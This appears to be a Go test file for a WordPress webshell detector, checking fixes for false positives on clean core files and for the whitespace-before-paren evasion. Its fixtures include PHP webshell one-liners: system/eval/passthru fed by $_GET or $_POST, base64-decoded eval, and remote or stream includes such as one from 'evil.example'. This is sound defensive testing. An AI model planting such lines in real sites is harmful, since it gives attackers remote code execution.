// wordpress_test.go — white-box precision tests for the shared lexical webshell
// heuristics in wordpress.go (suspiciousPHPHead and its boundary-aware helpers).
// These lock two false-positive fixes whose pre-fix behavior flagged unmodified
// WordPress core/config as CRITICAL — an alert-fatigue and (if auto-response is
// wired) self-DoS hazard.
package wordpress

import (
	"path/filepath"
	"testing"
)

// TestSuspiciousPHPHead_Rule6Precision locks the fix for the rule-6 over-match: a
// remote/stream wrapper only counts when it is the actual include/require target,
// so clean framework code (a header-docblock URL beside a require_once, the path
// text "wp-includes", or the word "required") is left alone, while a genuine
// remote/stream include still fires.
func TestSuspiciousPHPHead_Rule6Precision(t *testing.T) {
	clean := []string{
		// Stock wp-config tail: @link header URL + define(URL) + require_once.
		"<?php\n/** @link https://developer.wordpress.org/advanced-administration/wordpress/wp-config/ */\n" +
			"define('WP_HOME', 'https://example.com');\nrequire_once ABSPATH . 'wp-settings.php';\n",
		// Theme functions.php: header URL then a require of a LOCAL include.
		"<?php\n/**\n * @link https://developer.wordpress.org/themes/\n */\n" +
			"require get_parent_theme_file_path('/inc/back-compat.php');\n",
		// The exact substrings that used to match: "wp-includes" path text and the
		// word "required" in a validation string, each beside a bare URL.
		"<?php\n// see https://example.com for details\n$msg = 'this field is required';\n" +
			"$dir = ABSPATH . 'wp-includes/';\n",
	}
	for i, src := range clean {
		if ok, reason := suspiciousPHPHead(src); ok {
			t.Errorf("clean[%d] wrongly flagged as %q:\n%s", i, reason, src)
		}
	}

	malicious := []string{
		"<?php include('http://evil.example/x.php');",
		"<?php include_once(\"php://input\");",
		"<?php require $base . 'data://text/plain;base64,PD9waHA=';",
		"<?php @include \"phar://cache/x.phar/y.php\";",
	}
	for i, src := range malicious {
		if ok, _ := suspiciousPHPHead(src); !ok {
			t.Errorf("malicious[%d] should still fire: %q", i, src)
		}
	}
}

// TestSuspiciousPHPHead_Rule4FilesystemFP locks the boundary fix for codeSinks:
// core's WP_Filesystem() reading $_POST must not be read as a request-into-sink
// webshell just because "system(" is a substring of "filesystem(", while a real
// $_GET -> system() webshell still fires.
func TestSuspiciousPHPHead_Rule4FilesystemFP(t *testing.T) {
	core := "<?php\nfunction WP_Filesystem($args = false) {\n  $creds = $_POST['hostname'];\n  return $creds;\n}\n"
	if ok, reason := suspiciousPHPHead(core); ok {
		t.Errorf("WP_Filesystem()+$_POST wrongly flagged as %q", reason)
	}
	shell := "<?php system($_GET['cmd']);"
	if ok, _ := suspiciousPHPHead(shell); !ok {
		t.Error("a genuine $_GET -> system() webshell must still fire")
	}
}

// TestContainsCallAny_Boundary pins the identifier-boundary contract directly:
// a sink is matched only as a whole call name, never as the tail of a longer
// identifier.
func TestContainsCallAny_Boundary(t *testing.T) {
	if containsCallAny("wp_filesystem($_post['x'])", codeSinks) {
		t.Error("wp_filesystem( must not match the system( sink")
	}
	if containsCallAny("$x = my_retrieval($y);", codeSinks) {
		t.Error("retrieval( must not match the eval( sink")
	}
	if !containsCallAny("system($_get['cmd']);", codeSinks) {
		t.Error("a genuine system( call must match")
	}
	if !containsCallAny("foo(); eval($p);", codeSinks) {
		t.Error("a genuine eval( call must match")
	}
	if !containsCallAny("eval($p)", codeSinks) {
		t.Error("eval( at string start must match")
	}
}

// TestContainsCallAny_WhitespaceBeforeParen locks the whitespace-before-paren fix:
// PHP accepts spaces/tabs/newlines between a call name and its "(", so `@eval (…)`
// is a valid call and a well-worn evasion of a fixed "eval(" substring test. The
// spaced form must now match, WITHOUT resurrecting the identifier-boundary FPs
// (a space before the paren must not make "wp_filesystem (" match "system(", nor
// "evaluate (" match "eval(").
func TestContainsCallAny_WhitespaceBeforeParen(t *testing.T) {
	// PHP whitespace (space, tab, newline, CR, vtab, formfeed) between the name and
	// "(" is legal and a common evasion; every form below is a genuine sink call.
	shouldMatch := []string{
		"@eval ($_post['c'])",         // one space
		"eval\t($p)",                  // tab
		"system\n($_get['x'])",        // newline
		"shell_exec  ( $_post['c'] )", // multiple spaces
	}
	for _, s := range shouldMatch {
		if !containsCallAny(s, codeSinks) {
			t.Errorf("spaced sink %q must match", s)
		}
	}
	// A PHP comment between the name and "(" (e.g. "assert /**/ (") is technically
	// legal but exotic; the lexical helper is deliberately NOT expected to fold it,
	// so it stays out of the positive set. The negatives below prove the whitespace
	// tolerance did NOT resurrect the identifier-boundary false positives.
	shouldNotMatch := []string{
		"wp_filesystem ($_post['x'])", // left boundary still rejects, space or not
		"my_retrieval ($y);",          // "eval" is the tail of a longer identifier
		"we evaluate (the data)",      // "eval" followed by "uate", not space/paren
		"eval",                        // a bare name with no paren at all
	}
	for _, s := range shouldNotMatch {
		if containsCallAny(s, codeSinks) {
			t.Errorf("%q must NOT match a sink call", s)
		}
	}
}

// TestSuspiciousPHPHead_SpacedSinkEvasion locks the whitespace fix at the shared
// detector level: a stealth webshell that writes its sink with a space/tab before
// the paren — `@eval (…)`, `system (…)` — must still fire, so the evasion buys the
// attacker nothing across every checker that funnels through suspiciousPHPHead.
func TestSuspiciousPHPHead_SpacedSinkEvasion(t *testing.T) {
	malicious := []string{
		"<?php @eval (base64_decode($_POST['c'])); ?>",
		"<?php system ($_GET['cmd']); ?>",
		"<?php passthru\t($_REQUEST['x']); ?>",
	}
	for i, src := range malicious {
		if ok, _ := suspiciousPHPHead(src); !ok {
			t.Errorf("spaced-sink webshell[%d] must still fire: %q", i, src)
		}
	}
	// A benign line that merely mentions "evaluate (" next to $_POST must stay clean.
	benign := "<?php // we evaluate (the data) from $_POST later\n$x = 1;\n"
	if ok, reason := suspiciousPHPHead(benign); ok {
		t.Errorf("benign 'evaluate (' comment wrongly flagged as %q", reason)
	}
}

// TestCheckCore_CleanFrameworkNotFlagged is the end-to-end lock on the real emit
// path (checkCore -> suspiciousPHPHead): unmodified framework files — a header-URL
// + require_once loader, and a WP_Filesystem core file reading $_POST — must
// produce ZERO findings, while a genuinely malicious remote-include core file is
// still flagged core_injection.
func TestCheckCore_CleanFrameworkNotFlagged(t *testing.T) {
	tmp := t.TempDir()

	loader := filepath.Join(tmp, "wp-includes", "load.php")
	fsCore := filepath.Join(tmp, "wp-admin", "includes", "file.php")
	evil := filepath.Join(tmp, "wp-includes", "evil.php")

	coreTestWriteFile(t, loader,
		"<?php\n/** @link https://developer.wordpress.org/ */\nrequire_once ABSPATH . 'wp-settings.php';\n")
	coreTestWriteFile(t, fsCore,
		"<?php\nfunction WP_Filesystem($args = false) { return $_POST['hostname']; }\n")
	coreTestWriteFile(t, evil,
		"<?php\ninclude('http://evil.example/x.php');\n")

	findings := checkCore(Site{Root: tmp})

	flagged := map[string]bool{}
	for _, f := range findings {
		flagged[f.Target] = true
	}
	if flagged[loader] {
		t.Errorf("clean header-URL + require_once loader wrongly flagged: %s", loader)
	}
	if flagged[fsCore] {
		t.Errorf("clean WP_Filesystem()+$_POST core file wrongly flagged: %s", fsCore)
	}
	if !coreTestHasFinding(findings, "core_injection", evil) {
		t.Errorf("genuine remote include must still fire core_injection on %s", evil)
	}
}
